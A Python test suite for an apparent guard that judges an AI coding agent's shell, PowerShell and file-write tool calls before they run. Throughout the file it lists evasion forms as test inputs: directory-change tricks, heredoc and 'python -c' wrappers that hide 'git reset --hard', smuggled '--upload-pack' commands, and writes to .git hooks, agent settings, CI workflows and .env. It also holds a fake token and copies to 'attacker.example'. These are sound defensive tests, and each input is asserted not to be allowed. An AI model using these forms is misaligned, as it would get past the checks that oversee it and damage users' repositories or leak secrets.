"""The decision is about the repository the command really runs in."""

from __future__ import annotations

import os
import subprocess
import sys
import tempfile
import time
import unittest
from typing import Any
from unittest import mock

SRC = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "src")
sys.path.insert(0, SRC)

from safegit import engine, gitstate, policy, proc, scopeparse, shellscope  # noqa: E402
from safegit.verdicts import ALLOW, DENY, REQUIRE_OWNER  # noqa: E402

TOKEN = "k = 'gh" + "p_" + "aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5'"


def git(cwd: str, *args: str) -> None:
    subprocess.run(
        ["git", "-c", "user.email=a@b", "-c", "user.name=n", *args],
        cwd=cwd,
        check=True,
        capture_output=True,
    )


def decide(
    cwd: str, command: str, *, tool: str = "Bash", document: dict[str, Any] | None = None
) -> engine.Decision:
    base = policy.default_policy_dict()
    base.update(document or {})
    ctx = engine.EngineContext(cwd=cwd, policy=policy.from_dict(base), check_approvals=False)
    return engine.evaluate(tool, {"command": command}, ctx=ctx)


class RepoCase(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="safegit-truth-")
        self.addCleanup(self._tmp.cleanup)
        self.top = os.path.realpath(self._tmp.name)
        for name, branch in (("clean", "agent/work"), ("dirty", "agent/work"), ("onmain", "main")):
            self.make_repo(name, branch)
        self.write("dirty/a", "my work\n")
        self.clean = os.path.join(self.top, "clean")
        self.dirty = os.path.join(self.top, "dirty")

    def make_repo(self, name: str, branch: str) -> None:
        path = os.path.join(self.top, name)
        os.makedirs(os.path.join(path, "sub"))
        git(path, "init", "-q")
        git(path, "checkout", "-q", "-B", branch)
        self.write(name + "/a", "a\n")
        self.write(name + "/sub/b", "b\n")
        git(path, "add", "-A")
        git(path, "commit", "-qm", "x")

    def write(self, name: str, text: str) -> None:
        with open(os.path.join(self.top, name), "w", encoding="utf-8", newline="\n") as handle:
            handle.write(text)

    def verdict(self, command: str, *, cwd: str = "clean", **kwargs: Any) -> str:
        return decide(os.path.join(self.top, cwd), command, **kwargs).verdict


class DirectoryTests(RepoCase):
    def test_discard_is_judged_in_the_target_repository(self) -> None:
        self.assertEqual(self.verdict("git checkout -- a"), ALLOW)
        dirty = self.dirty.replace("\\", "/")
        for command in (
            "cd ../dirty && git checkout -- a",
            "cd ../dirty; git checkout -- a",
            "cd ../dirty\ngit checkout -- a",
            "cd ../dirty || exit 1; git checkout -- a",
            "(cd ../dirty && git checkout -- a)",
            "{ cd ../dirty; git checkout -- a; }",
            "{ cd ../dirty; }; git checkout -- a",
            "f() { cd ../dirty; }; f; git checkout -- a",
            "pushd ../dirty; git checkout -- a",
            "bash -c 'cd ../dirty && git checkout -- a'",
            "if true; then cd ../dirty; fi; git checkout -- a",
            "true && cd ../dirty && git checkout -- a",
            "false || cd ../dirty; git checkout -- a",
            "D=../dirty; cd $D && git checkout -- a",
            'D="../dirty"; cd "${D}" && git checkout -- a',
            'D=../dirty; git -C "$D" checkout -- a',
            "for d in ../clean ../dirty; do git -C $d checkout -- a; done",
            "cd '%s' && git checkout -- a" % dirty,
            "cd ../clean && cd ../dirty && git checkout -- a",
            "cd sub && cd ../../dirty && git checkout -- a",
            "command cd ../dirty && git checkout -- a",
            "env -C ../dirty git checkout -- a",
            "CDPATH=.. ; cd dirty && git checkout -- a",
            "cd $(echo ../dirty) && git checkout -- a",
            'cd "$SOMEWHERE" && git checkout -- a',
            "cd - && git checkout -- a",
            "D=../clean; D=../dirty; cd $D; git checkout -- a",
            "D=../dirty; false && D=../clean; cd $D && git checkout -- a",
            "D=../clean; read D; cd $D && git checkout -- a",
            "x=$(cd ../dirty && git checkout -- a)",
            'echo "$(cd ../dirty; git checkout -- a)"',
            "cd ../nowhere; cd ../dirty; git checkout -- a",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)

    def test_powershell_directory_changes(self) -> None:
        for command in (
            "cd ../dirty; git checkout -- a",
            "Set-Location -Path ../dirty; git checkout -- a",
            "Push-Location ../dirty\ngit checkout -- a",
            "$d = '../dirty'; cd $d; git checkout -- a",
            "& { cd ../dirty }; git checkout -- a",
            "if ($true) { sl ../dirty }; git checkout -- a",
            "cd $env:SOMEWHERE; git checkout -- a",
            "foreach ($d in '../clean','../dirty') { cd $d; git checkout -- a }",
            "pwsh -WorkingDirectory ../dirty -Command 'git checkout -- a'",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command, tool="PowerShell"), ALLOW)

    def test_the_current_directory_still_counts(self) -> None:
        """Following a cd adds a directory, it never replaces one."""
        for command in (
            "cd ../clean && git checkout -- a",
            "cd ../clean; git checkout -- a",
            "D=../clean; cd $D && git checkout -- a",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command, cwd="dirty"), ALLOW)

    def test_secret_scan_and_push_follow_the_directory(self) -> None:
        self.write("dirty/leak.py", TOKEN + "\n")
        self.assertEqual(
            self.verdict("cd ../dirty && git add leak.py && git commit -m x"), DENY
        )
        git(os.path.join(self.top, "onmain"), "remote", "add", "origin", "../rem.git")
        self.assertEqual(self.verdict("cd ../onmain && git push"), REQUIRE_OWNER)
        self.assertEqual(self.verdict("cd ../onmain && git status"), ALLOW)

    def test_protected_files_reached_by_cd(self) -> None:
        for command in (
            "cd .git && echo x > config",
            "cd .git/hooks && cp /dev/null pre-commit",
            "cd ../dirty/.git; rm config",
            "D=.git; cd $D && rm config",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)

    @unittest.skipUnless(os.name == "nt", "Git Bash paths")
    def test_git_bash_drive_paths(self) -> None:
        drive, rest = os.path.splitdrive(self.dirty)
        posix = "/" + drive[0].lower() + rest.replace("\\", "/")
        self.assertNotEqual(self.verdict("cd '%s' && git checkout -- a" % posix), ALLOW)
        self.assertNotEqual(self.verdict("git -C '%s' checkout -- a" % posix), ALLOW)


class ReviewFindings(RepoCase):
    """Independent review of the first version: understanding must not loosen."""

    R = "git checkout -- a"

    def test_a_cd_that_never_ran(self) -> None:
        for command in (
            "false && cd ../clean; R",
            "[ -n '' ] && cd ../clean; R",
            "false && cd ../clean || R",
            "if false; then\n echo x\n cd ../clean\nfi\nR",
            "f() {\n cd ../clean\n}\nR",
            "{ true; cd ../clean; } | cat; R",
            "cd ../clean extra; R",
            "cd ..\\clean; R",
            "cd ../clean >/nope/x; R",
            "Set-Location ../clean; R",
            "env cd ../clean; R",
            "timeout 5 cd ../clean && R",
            "pushd -n ../clean; R",
            "cd ../clean & R",
            "cd ../clean | cat; R",
            "cd ../clean\nR",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command.replace("R", self.R), cwd="dirty"), ALLOW)
        for command in (
            "if ($false) {\n cd ../clean\n}\nR",
            "cd ../clean -WhatIf; R",
            "try { cd ../clean } catch {}; R",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(
                    self.verdict(command.replace("R", self.R), cwd="dirty", tool="PowerShell"), ALLOW
                )

    def test_text_that_only_looks_like_data(self) -> None:
        for command in (
            "echo hi # <<EOF\nH\nEOF",
            "echo $((1<<x))\nH\nx",
            "echo ${a:-<<EOF}\nH\nEOF",
            'cat <<E"OF"\nfoo\nEOF\nH\nE',
            "cat <<EOF+\nfoo\nEOF+\nH",
            "bash.exe <<'EOF'\nH\nEOF",
            "cat <<'EOF' | bash.exe\nH\nEOF",
            "{ . /dev/stdin; } <<'EOF'\nH\nEOF",
            "xargs env <<'EOF'\nH\nEOF",
            "cat > x.sh <<'EOF'\nH\nEOF\nif true; then . ./x.sh; fi",
            "cat > x.sh <<'EOF'\nH\nEOF\ntrap '. ./x.sh' EXIT",
            "cat > x.sh <<'EOF'\nH\nEOF\nmake",
            "cat <<EOF\n${x:-$(H)}\nEOF",
            "case x in x) H;; esac",
            "bash.exe -c 'H'",
            "eval 'H'",
            "2>/dev/null H",
            "find . -name a -exec H ';'",
            "git.cmd reset --hard",
            "python3.12 -c \"import os; os.system('H')\"",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command.replace("H", "git reset --hard")), ALLOW)
        self.assertNotEqual(
            self.verdict("git commit -m @'\ndon't\n'@; git reset --hard", tool="PowerShell"), ALLOW
        )

    def test_values_that_changed_meanwhile(self) -> None:
        for command in (
            "D=.; IFS= read -r D <<< ../dirty; git -C \"$D\" checkout -- a",
            "D=.; D[0]=../dirty; git -C \"$D\" checkout -- a",
            "D=.; trap 'D=../dirty' DEBUG; git -C \"$D\" checkout -- a",
            "D=.; for i in 1 2; do git -C \"$D\" checkout -- a; D=../dirty; done",
            "read D <<< '. branch -D work'; git -C $D log \"$D\"",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)

    def test_writes(self) -> None:
        for command in (
            "sed --in s/a/b/ .env",
            "sed '1e rm -f .env' a",
            "sed -n 's/a/b/pw .env' a",
            "sed -n 'w.env' a",
            "export P=.env; python -c 'import os;open(os.environ[\"P\"],\"w\")'",
            "CDPATH=.git; cd hooks; rm x",
            "env -C.git rm config",
            "gzip -f .env 2>/dev/null",
            "npx prettier --write .github/workflows/ci.yml 2>&1",
            "git apply --stat --appl p.patch",
            "git -C .claude mv settings.json s2.json",
            "git mv .github gh",
            "rm -rf .github",
            "D=./; rm $D.git/config",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)
        self.assertNotEqual(self.verdict("Write-Output hi\\> .env", tool="PowerShell"), ALLOW)

    def test_unanswered_probe_is_not_an_absent_branch(self) -> None:
        git(self.clean, "branch", "unmerged")
        state = gitstate.probe(self.clean)
        with mock.patch.object(gitstate, "run_git", return_value=(-4, "", "budget")):
            self.assertTrue(gitstate.branch_exists(state, "unmerged"))
            self.assertEqual(gitstate.resolve_path_or_ref(state, "unmerged"), "unknown")
            self.assertFalse(gitstate.probe(self.dirty, cache=None).available)

    def test_pathological_text_is_bounded_and_blocked(self) -> None:
        for command in (
            "git reset --hard; echo $( true #" + '"$(' * 40 + "\n)",
            "git reset --hard" + "\n" * 31000 + "true",
            "git reset --hard;" + ";".join("V%d=x" % n for n in range(6000)) + ";$zz",
            "git reset --hard; " + "(" * 20000,
            "git reset --hard; " + '"$(' * 3000,
        ):
            with self.subTest(command=command[:40]):
                started = time.monotonic()
                self.assertNotEqual(self.verdict(command), ALLOW)
                self.assertLess(time.monotonic() - started, 10)



class SecondReviewFindings(RepoCase):
    """The second review: nothing new may be let through."""

    def test_not_plain(self) -> None:
        for command in (
            "/usr/bin/bash -c 'cd(){ :; }; cd ../clean && git checkout -- a'",
            "bash -c 'cd ../clean && git checkout -- a'",
            "cd '~/clean' && git checkout -- a",
            "cd ../clean | true && git checkout -- a",
            "cd ../clean | cat && git checkout -- a",
            "cat <<'EOF'\nEOF\r\ncat <<'A'\nEOF\ngit checkout -- a\nA\n",
            "cd - && git checkout -- a",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command, cwd="dirty"), ALLOW)

    def test_paths(self) -> None:
        for command in (
            "cd .git && cd .. && cd - && rm -f config",
            "cd .git/hook* && touch pre-commit",
            "uniq a $x.git/config 2>&1",
            "git log --output=.git/config 2>&1 && echo x",
            "sort -o.git/config a 2>&1",
            "printf 'zz\\n.git/config\\n' | xargs rm -f",
            "read -r null <<< .git/config; echo pwned > $null; echo .git/config",
            "git mv sub .github/.",
            "cd .github && git mv ../sub .",
            "git mv a .claude/.",
            "make -C .git x",
            "npm run x -- .env",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)

    def test_time(self) -> None:
        for tool, command in (
            ("Bash", "git reset --hard; node -e \"x=['a'" + "/**/" * 40 + "X'git status']\""),
            ("PowerShell", "git reset --hard; " + "@'\nx" * 30000),
        ):
            started = time.monotonic()
            self.assertNotEqual(self.verdict(command, tool=tool), ALLOW)
            self.assertLess(time.monotonic() - started, 8)



class ThirdReviewFindings(RepoCase):
    """The third review: forms an exact-looking reading had let through."""

    def test_git_writes_guarded_paths(self) -> None:
        for command in (
            "git checkout old -- .claude/settings.json 2>/dev/null",
            "git restore --source=old .claude/settings.json 2>/dev/null",
            "git worktree add .claude/hooks/w 2>/dev/null",
            "git init .claude/hooks/q 2>/dev/null",
            "git add -f .env && git commit -m x 2>/dev/null",
            "git mv evil.yml {,.}github/workflows",
            "git mv a.txt $'\\x2egithub/workflows/q'",
            "git mv template id_rsa",
            "cat <<'E' > h.sh\ngit reset --hard\nE\ngit fetch --upload-pack='sh ./h.sh' .",
            "cat <<'E' > h.sh\ngit reset --hard\nE\ngit grep -O./h.sh hi",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)

    def test_programs_that_are_not_part_of_the_text(self) -> None:
        self.write("clean/t1.py", "print(1)\n")
        for command in (
            "python t1.py",
            "python t[1].py",
            "python -m unittest t1",
            "node --test evil*.mjs",
            "node --test --test-reporter=./rep.mjs ok.test.mjs",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)


class ReadersStayFree(RepoCase):
    """Reading a guarded path was free before; additional findings keep it so."""

    def test_readers(self) -> None:
        for tool, command in (
            ("PowerShell", "Get-Content .github/workflows/ci.yml | Select -First 70"),
            ("PowerShell", "$c = Get-Content .github/workflows/ci.yml"),
            ("Bash", "find . -name x -not -path ./.git/x"),
            ("Bash", "cd sub && grep -o process.env.HOME b | sort | uniq -c"),
        ):
            with self.subTest(command=command):
                self.assertEqual(self.verdict(command, tool=tool), ALLOW)

    def test_writers(self) -> None:
        for command in (
            "cd .git && find . -name config -delete",
            "cd .git && sort -o config config",
            "cd .git && rm config",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)


class GitWritesGuardedFiles(RepoCase):
    def setUp(self) -> None:
        super().setUp()
        git(self.clean, "checkout", "-q", "-b", "old")
        for name in (".claude/settings.json", ".github/workflows/ci.yml", "sub/b"):
            os.makedirs(os.path.dirname(os.path.join(self.clean, name)), exist_ok=True)
            self.write("clean/" + name, "weak\n")
        git(self.clean, "add", "-A")
        git(self.clean, "commit", "-qm", "weak")
        git(self.clean, "checkout", "-q", "agent/work")

    def test_guarded(self) -> None:
        for command in (
            "git checkout old -- .claude/settings.json",
            "git checkout old .claude/settings.json",
            "git checkout old -- .claude",
            "git checkout old -- .github",
            "git checkout old -- .",
            "git checkout old -- :/",
            "git checkout old -- ':(top).claude/settings.json'",
            "git checkout old -- '.cl*'",
            "git restore --source=old .claude/settings.json",
            "git restore -s old -- .claude",
            "git restore -Wsold .claude/settings.json",
            "git restore --sour old .claude/settings.json",
            "git restore --source=old --pathspec-from-file=list",
            "git init --separate-git-dir .git/x ../y",
            "git clone ../dirty .claude/hooks/c -b main",
            "git restore -sold .",
            "git restore -s --output=pwned .",
            "git checkout agent/work...old -- '*.json'",
            "git checkout nowhere -- .",
            "git checkout nowhere -- ./",
            "git checkout nowhere -- .\\",
            "git checkout nowhere -- ./.",
            "git reset old -- .claude/settings.json",
            "git checkout nowhere -- .claude/settings.json",
            "git worktree add .claude/hooks/w",
            "git worktree add -b x .git/hooks/w old",
            "git init .claude/hooks/q",
            "git clone ../dirty .claude/hooks/c",
            "cd sub && git checkout old -- ../.claude/settings.json",
            "git -C sub checkout old -- ../.claude",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)

    def test_a_tree_is_never_an_option_of_our_own_git(self) -> None:
        self.verdict("git restore -s --output=pwned .")
        self.assertFalse(os.path.exists(os.path.join(self.clean, "pwned")))

    def test_a_rename_does_not_hide_a_file(self) -> None:
        git(self.clean, "checkout", "-q", "old")
        os.makedirs(os.path.join(self.clean, "moved"))
        git(self.clean, "mv", ".claude/settings.json", "moved/renamed.json")
        git(self.clean, "commit", "-qm", "rename")
        self.assertNotEqual(self.verdict("git checkout old~1 -- '*.json'"), ALLOW)

    def test_judging_runs_no_hook_and_leaves_the_index_alone(self) -> None:
        self.write("clean/.git/hooks/post-index-change", "#!/bin/sh\ntouch ../hook-ran\n")
        os.chmod(os.path.join(self.clean, ".git", "hooks", "post-index-change"), 0o755)
        os.utime(os.path.join(self.clean, "a"), (1, 1))
        index = os.path.join(self.clean, ".git", "index")
        with open(index, "rb") as handle:
            before = handle.read()
        self.verdict("git checkout old -- .")
        with open(index, "rb") as handle:
            self.assertEqual(handle.read(), before)
        self.assertFalse(os.path.exists(os.path.join(self.top, "hook-ran")))

    def test_many_changed_files_are_judged_in_time(self) -> None:
        git(self.clean, "checkout", "-q", "old")
        os.makedirs(os.path.join(self.clean, "many"))
        for number in range(1500):
            self.write("clean/many/f%d" % number, str(number))
        git(self.clean, "add", "-A")
        git(self.clean, "commit", "-qm", "many")
        git(self.clean, "checkout", "-q", "agent/work")
        self.assertEqual(self.verdict("git checkout old -- many"), ALLOW)

    def test_free(self) -> None:
        for command in (
            "git checkout old -- sub/b",
            "git checkout old",
            "git checkout -b .claude-notes",
            "git checkout HEAD -- sub/b",
            "git restore --source=old sub",
            "git worktree add ../wt old",
            "git worktree add ../wt-x -b feature/credentials",
            "git worktree add ../wt-y feature/credentials",
            "git init ../fresh",
            "git reset old",
        ):
            with self.subTest(command=command):
                self.assertEqual(self.verdict(command), ALLOW)


class FourthReviewFindings(RepoCase):
    """The fourth review: the limits themselves must not switch a rule off."""

    def slow(self, word: str) -> Any:
        real = proc.run_bounded

        def call(command: list[str], **kwargs: Any) -> Any:
            if word in command:
                raise subprocess.TimeoutExpired(command, 1)
            return real(command, **kwargs)

        return mock.patch.object(proc, "run_bounded", call)

    def write_verdict(self, name: str) -> str:
        ctx = engine.EngineContext(
            cwd=self.clean,
            policy=policy.from_dict(policy.default_policy_dict()),
            check_approvals=False,
        )
        path = os.path.join(self.clean, *name.split("/"))
        return engine.evaluate("Write", {"file_path": path, "content": "x"}, ctx=ctx).verdict

    def test_a_slow_git_does_not_unguard_files(self) -> None:
        for word in ("rev-parse", "status", "stash", "worktree", "symbolic-ref"):
            with self.subTest(word=word), self.slow(word):
                self.assertEqual(self.write_verdict(".claude/settings.json"), DENY)
                self.assertEqual(self.write_verdict(".git/hooks/pre-commit"), DENY)
                self.assertEqual(self.write_verdict(".github/workflows/q.yml"), REQUIRE_OWNER)
                self.assertEqual(self.verdict("echo x > .claude/settings.json"), DENY)

    def test_a_remote_share_is_matched_by_name(self) -> None:
        if os.name != "nt":
            self.skipTest("UNC paths")
        ctx = engine.EngineContext(
            cwd=self.clean,
            policy=policy.from_dict(policy.default_policy_dict()),
            check_approvals=False,
        )
        path = "\\\\fileserver.example\\work\\repo\\.claude\\settings.json"
        decision = engine.evaluate("Write", {"file_path": path, "content": "x"}, ctx=ctx)
        self.assertEqual(decision.verdict, DENY)
        with shellscope.own_host(path):
            self.assertFalse(shellscope.is_remote_path(path))
        self.assertTrue(shellscope.is_remote_path(path))

    def test_decisions_name_the_repository_they_are_bound_to(self) -> None:
        for command in ("echo x > .circleci/config.yml", "cd ../dirty && echo x > .circleci/c.yml"):
            roots = {
                decide(os.path.join(self.top, cwd), command).evidence["repo"]["root"]
                for cwd in ("clean", "onmain")
            }
            self.assertEqual(len(roots), 2, command)

    def test_unresolved_spellings_on_a_share_are_not_allowed(self) -> None:
        if os.name != "nt":
            self.skipTest("UNC paths")
        for tail in (
            ".claude\\x\\..\\settings.json",
            ".claude.\\settings.json",
            "GIT~1\\hooks\\pre-commit",
            "notes.txt",
        ):
            path = "\\\\fileserver.example\\work\\repo\\" + tail
            ctx = engine.EngineContext(
                cwd=self.clean,
                policy=policy.from_dict(policy.default_policy_dict()),
                check_approvals=False,
            )
            decision = engine.evaluate("Write", {"file_path": path, "content": "x"}, ctx=ctx)
            wanted = REQUIRE_OWNER if tail == "notes.txt" else DENY
            self.assertEqual(decision.verdict, wanted, path)
        self.assertEqual(self.verdict("node -e \"// a\" // b"), ALLOW)

    def test_a_decoy_does_not_hide_the_repository(self) -> None:
        os.makedirs(os.path.join(self.clean, ".claude", ".git"))
        self.assertFalse(engine._is_git_entry(os.path.join(self.clean, ".claude", ".git")))
        linked = os.path.join(self.top, "linked")
        os.makedirs(linked)
        for name in ("HEAD", "commondir"):
            self.write("linked/" + name, "x")
        self.assertTrue(engine._is_git_entry(linked))
        with self.slow("rev-parse"):
            self.assertEqual(self.write_verdict(".claude/settings.json"), DENY)

    def test_stashes_that_were_not_counted_are_kept(self) -> None:
        with self.slow("stash"):
            for command in ("git stash clear", "git stash drop"):
                self.assertNotEqual(self.verdict(command), ALLOW)

    def test_nothing_is_changed_on_unanswered_questions(self) -> None:
        for command in ("git checkout -f main && git push", "git checkout -f main; git push origin HEAD"):
            self.write("clean/main", "x")
            with self.subTest(command=command), self.slow("show-ref"), self.slow("rev-list"):
                self.assertNotEqual(self.verdict(command), ALLOW)
        with self.slow("rev-list"):
            self.assertEqual(self.verdict("git status"), ALLOW)

    def test_no_approval_without_a_known_repository(self) -> None:
        ctx = engine.EngineContext(
            cwd=self.clean, policy=policy.from_dict(policy.default_policy_dict())
        )
        with self.slow("symbolic-ref"), mock.patch.object(engine, "_try_approval") as approval:
            decision = engine.evaluate(
                "Bash", {"command": "echo x > .circleci/config.yml"}, ctx=ctx
            )
        self.assertEqual(decision.verdict, REQUIRE_OWNER)
        approval.assert_not_called()

    def test_a_slow_git_behind_a_link(self) -> None:
        os.makedirs(os.path.join(self.clean, ".claude"))
        target = os.path.join(self.clean, ".claude")
        # Outside any repository, and inside another one.
        for link in (os.path.join(self.top, "link"), os.path.join(self.dirty, "link")):
            if os.name == "nt":
                subprocess.run(
                    ["cmd", "/c", "mklink", "/J", link, target], check=True, capture_output=True
                )
            else:
                os.symlink(target, link)
            ctx = engine.EngineContext(
                cwd=link,
                policy=policy.from_dict(policy.default_policy_dict()),
                check_approvals=False,
            )
            path = os.path.join(link, "settings.json")
            for word in ("rev-parse", "symbolic-ref"):
                with self.subTest(link=link, word=word), self.slow(word):
                    decision = engine.evaluate("Write", {"file_path": path}, ctx=ctx)
                    self.assertEqual(decision.verdict, DENY)
                    decision = engine.evaluate("Bash", {"command": "echo x > settings.json"}, ctx=ctx)
                    self.assertEqual(decision.verdict, DENY)

    def test_a_slow_git_and_a_link_that_leads_out(self) -> None:
        shared = os.path.join(self.dirty, "shared")
        os.makedirs(shared)
        hooks = os.path.join(self.clean, ".git", "hooks")
        for name in os.listdir(hooks) if os.path.isdir(hooks) else ():
            os.remove(os.path.join(hooks, name))
        if os.path.isdir(hooks):
            os.rmdir(hooks)
        if os.name == "nt":
            subprocess.run(["cmd", "/c", "mklink", "/J", hooks, shared], check=True, capture_output=True)
        else:
            os.symlink(shared, hooks)
            os.makedirs(os.path.join(self.clean, ".claude"))
            self.write("dirty/settings.json", "{}")
            os.symlink(
                os.path.join(self.dirty, "settings.json"),
                os.path.join(self.clean, ".claude", "settings.json"),
            )
        for word in ("rev-parse", "symbolic-ref", "no-such-word"):
            with self.subTest(word=word), self.slow(word):
                self.assertEqual(self.write_verdict(".git/hooks/pre-commit"), DENY)
                self.assertEqual(self.write_verdict(".claude/settings.json"), DENY)

    def test_too_complex_is_denied(self) -> None:
        for tail in ("(" * 8000, 'python -c "' + "'a/b' " * 20000 + '"'):
            started = time.monotonic()
            self.assertEqual(self.verdict("git reset --hard\n" + tail, cwd="dirty"), DENY)
            self.assertLess(time.monotonic() - started, 10)


class BoundedProbeTests(RepoCase):
    def hang(self) -> None:
        self.write("slow.py", "import sys, time\ntime.sleep(30)\nsys.stdout.write(sys.stdin.read())\n")
        self.write("clean/.gitattributes", "*.dat filter=slow\n")
        self.write("clean/a.dat", "1\n")
        git(self.clean, "add", "-A")
        git(self.clean, "commit", "-qm", "dat")
        script = os.path.join(self.top, "slow.py").replace("\\", "/")
        git(
            self.clean,
            "config",
            "filter.slow.clean",
            '"%s" "%s"' % (sys.executable.replace("\\", "/"), script),
        )
        # Same size: git has to run the filter to compare the content.
        self.write("clean/a.dat", "2\n")

    def test_hanging_filter_cannot_outlive_the_budget(self) -> None:
        self.hang()
        started = time.monotonic()
        with mock.patch.object(gitstate, "DEFAULT_BUDGET_SECONDS", 2.0):
            verdict = self.verdict("git commit -am x")
        self.assertLess(time.monotonic() - started, 12)
        self.assertNotEqual(verdict, ALLOW)

    def test_commands_without_git_do_not_probe(self) -> None:
        with mock.patch.object(gitstate, "run_git", side_effect=AssertionError("probed")):
            self.assertEqual(self.verdict("ls -la sub | head -3"), ALLOW)

    def test_timeout_ends_grandchildren(self) -> None:
        marker = os.path.join(self.top, "marker")
        child = "import time,sys; time.sleep(3); open(sys.argv[1],'w').write('alive')"
        parent = (
            "import subprocess,sys,time; subprocess.Popen([sys.executable,'-c',sys.argv[2],sys.argv[1]]);"
            " time.sleep(30)"
        )
        started = time.monotonic()
        with self.assertRaises(subprocess.TimeoutExpired):
            proc.run_bounded(
                [sys.executable, "-c", parent, marker, child], cwd=None, env=None, timeout=1.0
            )
        self.assertLess(time.monotonic() - started, 4)
        time.sleep(3.5)
        self.assertFalse(os.path.exists(marker))

    def test_run_bounded_returns_output_and_input(self) -> None:
        code, out, err = proc.run_bounded(
            [sys.executable, "-c", "import sys; print(sys.stdin.read()); sys.exit(3)"],
            cwd=None,
            env=None,
            timeout=20,
            input_text="hello",
        )
        self.assertEqual((code, out.strip(), err), (3, "hello", ""))

    def test_one_budget_for_many_repositories(self) -> None:
        with gitstate.decision_budget(0.3):
            time.sleep(0.4)
            code, _, reason = gitstate.run_git(
                ["status"], cwd=self.clean, timeout=5, env=gitstate.build_env(), git_executable="git"
            )
        self.assertEqual((code, reason), (-4, gitstate.STATE_REASON_BUDGET))

    @unittest.skipUnless(os.name == "nt", "UNC paths")
    def test_remote_paths_are_never_touched(self) -> None:
        touched: list[str] = []
        real = os.path.realpath

        def spy(path: Any, **kwargs: Any) -> str:
            touched.append(str(path))
            return real(path, **kwargs)

        with mock.patch("os.path.realpath", spy):
            for command in (
                "cp a //attacker.example/share/x",
                "echo x > '\\\\attacker.example\\share\\x'",
                "cat //attacker.example/share/x",
                "git -C //attacker.example/share status",
                "cd //attacker.example/share && git status",
            ):
                self.verdict(command)
        self.assertFalse([path for path in touched if "attacker" in path])
        for local in ("\\\\localhost\\c$\\x", "\\\\?\\C:\\x", "C:/x", "/c/x"):
            self.assertFalse(shellscope.is_remote_path(local), local)
        self.assertTrue(shellscope.is_remote_path("\\\\?\\UNC\\attacker\\x"))


class ExecutedTextTests(RepoCase):
    def test_text_that_is_executed(self) -> None:
        for command in (
            "cat <<EOF\n$(git reset --hard)\nEOF",
            "cat <<EOF\n`git reset --hard`\nEOF",
            "cat <<EOF\nit's $(git reset --hard)\nEOF",
            "bash <<'EOF'\ngit reset --hard\nEOF",
            "cat <<'EOF' | bash\ngit reset --hard\nEOF",
            "cat > x.sh <<'EOF'\ngit reset --hard\nEOF\n./x.sh",
            "cat > x.sh <<'EOF'\ngit reset --hard\nEOF\n. x.sh",
            "cat > x.sh <<'EOF'\ngit reset --hard\nEOF\nchmod +x x.sh && x.sh",
            "cat <<EOF; git reset --hard\ntext\nEOF",
            "cat <<EOF\ntext\nEOF\ngit reset --hard",
            'echo "`git reset --hard`"',
            "python -c \"import os; os.system('git reset --hard')\"",
            "python -c \"import subprocess as s; s.run(['git', 'reset', '--hard'])\"",
            "node -e \"require('child_process').execSync('cd /x; git reset --hard')\"",
            "python - <<'EOF'\nimport os\nos.system('git reset --hard')\nEOF",
            "X=--hard; git reset $X",
            "echo x >& .git/config",
            "echo x &> .git/config",
            "sed -i s/a/b/ .git/config",
            "sed -n 'w .git/hooks/pre-commit' a",
            "echo x | tee .git/config",
            "F=.git/config; rm $F",
            "git mv a .github/workflows/x.yml",
            "git mv a .safegit/safegit.policy.json",
            "git mv -f a sub/b",
            "echo x > .env.local",
        ):
            with self.subTest(command=command):
                self.assertNotEqual(self.verdict(command), ALLOW)

    def test_many_literals_do_not_hide_a_command(self) -> None:
        noise = ";".join("f('git status %d')" % number for number in range(80))
        command = 'python -c "%s; f(\'git reset --hard\')"' % noise
        self.assertNotEqual(self.verdict(command), ALLOW)


class ParseTests(unittest.TestCase):
    def test_heredoc_without_terminator_is_left_alone(self) -> None:
        text = "cat <<EOF\ngit reset --hard"
        self.assertEqual(shellscope.extract_heredocs(text), (text, []))

    def test_subshell_commands_are_seen_once(self) -> None:
        parsed = scopeparse.parse("(cd x && git status); git log")
        found = [command.argv for command in parsed.commands if command.argv[0] == "git"]
        self.assertEqual(found, [("git", "log"), ("git", "status")])


if __name__ == "__main__":
    unittest.main()
